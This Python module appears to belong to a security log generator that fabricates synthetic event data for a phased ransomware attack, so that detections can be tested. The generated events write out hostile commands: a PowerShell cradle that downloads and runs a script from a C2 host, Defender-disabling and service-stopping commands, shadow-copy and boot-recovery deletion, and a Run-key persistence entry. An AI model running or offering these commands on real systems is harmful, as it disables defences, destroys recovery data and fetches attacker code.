"""
Ransomware Attack Scenario
===========================
Simulates a complete ransomware attack chain:

  Phase 1: Phishing email with macro document (proxy logs + email indicators)
  Phase 2: PowerShell download cradle execution (encoded commands)
  Phase 3: Disabling security tools (stopping AV services, deleting shadows)
  Phase 4: Mass file encryption (rapid file modification events)
  Phase 5: Ransom note creation and persistence

MITRE ATT&CK Techniques:
  T1566.001  Phishing: Spearphishing Attachment
  T1204.002  User Execution: Malicious File
  T1059.001  Command and Scripting Interpreter: PowerShell
  T1562.001  Impair Defenses: Disable or Modify Tools
  T1490     Inhibit System Recovery
  T1486     Data Encrypted for Impact
  T1547.001  Boot/Logon Autostart Execution: Registry Run Keys
  T1070.004  Indicator Removal: File Deletion
"""

import random
from datetime import datetime, timedelta
from typing import Any, Dict, List, Optional

from splunkforge.generators.endpoint_events import EndpointEventGenerator
from splunkforge.generators.network_events import NetworkEventGenerator
from splunkforge.generators.sysmon_events import SysmonEventGenerator
from splunkforge.generators.base_generator import SecurityEvent
from splunkforge.scenarios.scenario_engine import ScenarioResult
from splunkforge.utils import (
    get_logger,
    random_external_ip,
    random_internal_ip,
    random_username,
    random_hostname,
    random_base64_payload,
    now_utc,
)

logger = get_logger("scenarios.ransomware")

# File extensions targeted by ransomware
_ENCRYPTED_EXTENSIONS = [
    ".docx", ".xlsx", ".pptx", ".pdf", ".jpg", ".png", ".zip",
    ".bak", ".sql", ".mdb", ".accdb", ".pst", ".ost",
]

# Ransom note filenames
_RANSOM_NOTE_NAMES = [
    "README_FOR_DECRYPT.txt",
    "HOW_TO_RECOVER.html",
    "DECRYPT_FILES.txt",
    "!!! IMPORTANT READ ME !!!.txt",
    "YOUR_FILES_ARE_ENCRYPTED.html",
]

# Security services commonly disabled by ransomware
_SECURITY_SERVICES = [
    "WinDefend", "MsMpSvc", "WdNisSvc", "SentinelAgent",
    "CrowdStrike", "CSAgent", "cbdefense", "SEDService",
    "ekrn", "AVP", "TrueKeyService",
]


class RansomwareScenario:
    """
    Ransomware attack scenario simulator.

    Models a Ryuk/LockBit/ALPHV-style ransomware attack from initial phishing
    through file encryption and ransom note delivery.
    """

    SCENARIO_NAME = "ransomware"

    def run(
        self,
        start_time: Optional[datetime] = None,
        target_count: int = 50,
        duration: int = 60,
        attacker_ip: Optional[str] = None,
        victim_host: Optional[str] = None,
        victim_user: Optional[str] = None,
        **kwargs: Any,
    ) -> ScenarioResult:
        """
        Execute the ransomware scenario.

        Args:
            start_time: Scenario start time.
            target_count: Number of files to simulate encrypting.
            duration: Scenario duration in minutes.
            attacker_ip: C2 server IP.
            victim_host: Victim workstation hostname.
            victim_user: Victim username.

        Returns:
            ScenarioResult with all attack events.
        """
        if start_time is None:
            start_time = now_utc() - timedelta(hours=1, minutes=30)

        c2_ip = attacker_ip or random_external_ip()
        victim = victim_host or random_hostname(prefix="WKSTN")
        user = victim_user or random_username()

        ep_gen = EndpointEventGenerator(default_host=victim)
        net_gen = NetworkEventGenerator()
        sysmon_gen = SysmonEventGenerator(default_host=victim)

        all_events: List[SecurityEvent] = []
        current_time = start_time

        logger.info(
            "[Ransomware] Victim: %s@%s | C2: %s | Encrypting ~%d files",
            user, victim, c2_ip, target_count
        )

        # ------------------------------------------------------------------
        # Phase 1: Initial Access via Phishing
        # ------------------------------------------------------------------
        logger.info("[Phase 1] Phishing with malicious document")

        # Proxy log showing download of phishing document
        doc_name = random.choice([
            "invoice_payment.docm",
            "updated_salary_info.xlsm",
            "urgent_notice.docm",
            "shipping_documents.docm",
        ])
        phish_proxy = net_gen.generate_proxy(
            timestamp=current_time,
            src_ip=random_internal_ip(),
            url=f"https://{c2_ip}/{doc_name}",
            method="GET",
            status_code=200,
            malicious=True,
        )
        phish_proxy.data["bytes_out"] = random.randint(100000, 800000)
        all_events.append(phish_proxy)
        current_time += timedelta(seconds=random.uniform(10, 60))

        # User opens document (Word process)
        winword = ep_gen.generate_process_create(
            timestamp=current_time,
            process_name="WINWORD.EXE",
            command_line=f"WINWORD.EXE /n C:\\Users\\{user}\\Downloads\\{doc_name}",
            user=user,
            host=victim,
            malicious=False,
        )
        all_events.append(winword)
        current_time += timedelta(seconds=random.uniform(30, 120))

        # Macro enables and spawns cmd
        cmd_spawn = sysmon_gen.generate_process_create(
            timestamp=current_time,
            image="C:\\Windows\\System32\\cmd.exe",
            parent_image=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
            command_line=f"cmd.exe /c powershell.exe -NonI -W Hidden -Enc {random_base64_payload(80, 150)}",
            user=user,
            host=victim,
            malicious=True,
        )
        cmd_spawn.severity = "critical"
        all_events.append(cmd_spawn)
        current_time += timedelta(seconds=random.uniform(2, 8))

        # ------------------------------------------------------------------
        # Phase 2: PowerShell Download Cradle
        # ------------------------------------------------------------------
        logger.info("[Phase 2] PowerShell download cradle execution")

        ps_encoded = ep_gen.generate_powershell(
            timestamp=current_time,
            script_block=f"IEX(New-Object Net.WebClient).DownloadString('http://{c2_ip}/stage2.ps1')",
            encoded=True,
            malicious=True,
        )
        ps_encoded.severity = "critical"
        all_events.append(ps_encoded)
        current_time += timedelta(seconds=random.uniform(3, 15))

        # Stage 2 download
        stage2_dl = net_gen.generate_proxy(
            timestamp=current_time,
            src_ip=random_internal_ip(),
            url=f"http://{c2_ip}/stage2.ps1",
            method="GET",
            status_code=200,
            malicious=True,
        )
        stage2_dl.data["bytes_out"] = random.randint(5000, 50000)
        all_events.append(stage2_dl)
        current_time += timedelta(seconds=random.uniform(5, 20))

        # Ransomware binary dropped
        ransom_drop = sysmon_gen.generate_file_create(
            timestamp=current_time,
            target_filename=r"C:\ProgramData\svchost.exe",
            process="powershell.exe",
            malicious=True,
        )
        all_events.append(ransom_drop)
        current_time += timedelta(seconds=random.uniform(2, 10))

        # ------------------------------------------------------------------
        # Phase 3: Defense Evasion / Disabling Security Tools
        # ------------------------------------------------------------------
        logger.info("[Phase 3] Disabling security tools and shadow copies")

        # Disable Windows Defender real-time monitoring
        disable_av = ep_gen.generate_powershell(
            timestamp=current_time,
            script_block="Set-MpPreference -DisableRealtimeMonitoring $true; Set-MpPreference -DisableIOAVProtection $true",
            malicious=True,
        )
        disable_av.severity = "critical"
        all_events.append(disable_av)
        current_time += timedelta(seconds=random.uniform(2, 8))

        # Stop security services
        for svc in random.sample(_SECURITY_SERVICES, min(4, len(_SECURITY_SERVICES))):
            stop_svc = ep_gen.generate_process_create(
                timestamp=current_time,
                process_name="cmd.exe",
                command_line=f"net stop {svc} /y",
                user=user,
                host=victim,
                malicious=True,
            )
            all_events.append(stop_svc)
            current_time += timedelta(seconds=random.uniform(1, 5))

        # Delete shadow copies (standard pre-ransomware step)
        vss_cmds = [
            "vssadmin.exe delete shadows /all /quiet",
            "wmic shadowcopy delete",
            "bcdedit.exe /set {default} bootstatuspolicy ignoreallfailures",
            "bcdedit.exe /set {default} recoveryenabled no",
            "wbadmin delete catalog -quiet",
        ]
        for cmd in vss_cmds:
            proc_name = cmd.split(".exe")[0].split("/")[-1].strip() + ".exe"
            vss_event = ep_gen.generate_process_create(
                timestamp=current_time,
                process_name=proc_name,
                command_line=cmd,
                user=user,
                host=victim,
                malicious=True,
            )
            vss_event.severity = "critical"
            all_events.append(vss_event)
            current_time += timedelta(seconds=random.uniform(1, 8))

        # ------------------------------------------------------------------
        # Phase 4: Mass File Encryption
        # ------------------------------------------------------------------
        logger.info("[Phase 4] Simulating mass file encryption (%d files)", target_count)

        # Ransomware process creation
        ransom_proc = ep_gen.generate_process_create(
            timestamp=current_time,
            process_name="svchost.exe",
            parent_process="cmd.exe",
            command_line=r"C:\ProgramData\svchost.exe --encrypt",
            user=user,
            host=victim,
            malicious=True,
        )
        ransom_proc.severity = "critical"
        all_events.append(ransom_proc)
        current_time += timedelta(seconds=2)

        # Rapid file modification events (simulating encryption)
        dirs = [
            r"C:\Users\{u}\Documents",
            r"C:\Users\{u}\Desktop",
            r"C:\Users\{u}\Downloads",
            r"\\FILESVR-001\Finance$",
            r"\\FILESVR-001\HR$",
        ]
        for i in range(target_count):
            ext = random.choice(_ENCRYPTED_EXTENSIONS)
            dir_tmpl = random.choice(dirs)
            directory = dir_tmpl.format(u=user)
            fname = f"file_{random.randint(1000, 9999)}{ext}.{random_hex_short()}"
            full_path = f"{directory}\\{fname}"

            encrypt_event = sysmon_gen.generate_file_create(
                timestamp=current_time,
                target_filename=full_path,
                process=r"C:\ProgramData\svchost.exe",
                malicious=True,
            )
            encrypt_event.data["file_size"] = random.randint(10000, 50000000)
            encrypt_event.data["action"] = "encrypted"
            all_events.append(encrypt_event)
            # Rapid encryption: files modified every 0.1–2 seconds
            current_time += timedelta(seconds=random.uniform(0.1, 2.0))

        # ------------------------------------------------------------------
        # Phase 5: Ransom Note and C2 Beacon
        # ------------------------------------------------------------------
        logger.info("[Phase 5] Dropping ransom notes and C2 beacon")

        note_name = random.choice(_RANSOM_NOTE_NAMES)

        # Drop ransom note in each directory
        for dir_tmpl in dirs:
            directory = dir_tmpl.format(u=user)
            note_event = sysmon_gen.generate_file_create(
                timestamp=current_time,
                target_filename=f"{directory}\\{note_name}",
                process=r"C:\ProgramData\svchost.exe",
                malicious=True,
            )
            note_event.data["action"] = "ransom_note"
            all_events.append(note_event)
            current_time += timedelta(seconds=random.uniform(0.5, 2))

        # C2 beacon / callback after encryption
        c2_beacon = sysmon_gen.generate_network_connect(
            timestamp=current_time,
            dst_ip=c2_ip,
            dst_port=443,
            process=r"C:\ProgramData\svchost.exe",
            malicious=True,
        )
        c2_beacon.severity = "critical"
        all_events.append(c2_beacon)

        # Persistence via registry
        persist = sysmon_gen.generate_registry(
            timestamp=current_time + timedelta(seconds=5),
            key=r"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
            value_name="SystemUpdate",
            value_data=r"C:\ProgramData\svchost.exe",
            malicious=True,
        )
        persist.severity = "critical"
        all_events.append(persist)

        all_events.sort(key=lambda e: e.timestamp)

        metadata = {
            "c2_ip": c2_ip,
            "victim_host": victim,
            "victim_user": user,
            "files_encrypted": target_count,
            "ransom_note": note_name,
            "phases": [
                "initial_access", "powershell_download",
                "defense_evasion", "encryption", "ransom_note"
            ],
            "mitre_techniques": [
                "T1566.001", "T1204.002", "T1059.001",
                "T1562.001", "T1490", "T1486", "T1547.001", "T1070.004",
            ],
        }

        return ScenarioResult(
            scenario_name=self.SCENARIO_NAME,
            attack_events=all_events,
            benign_events=[],
            metadata=metadata,
            start_time=start_time,
            end_time=all_events[-1].timestamp,
        )


def random_hex_short(length: int = 6) -> str:
    """Return a short random hex string for encrypted file extensions."""
    import random as _r
    return "".join(_r.choices("0123456789abcdef", k=length))
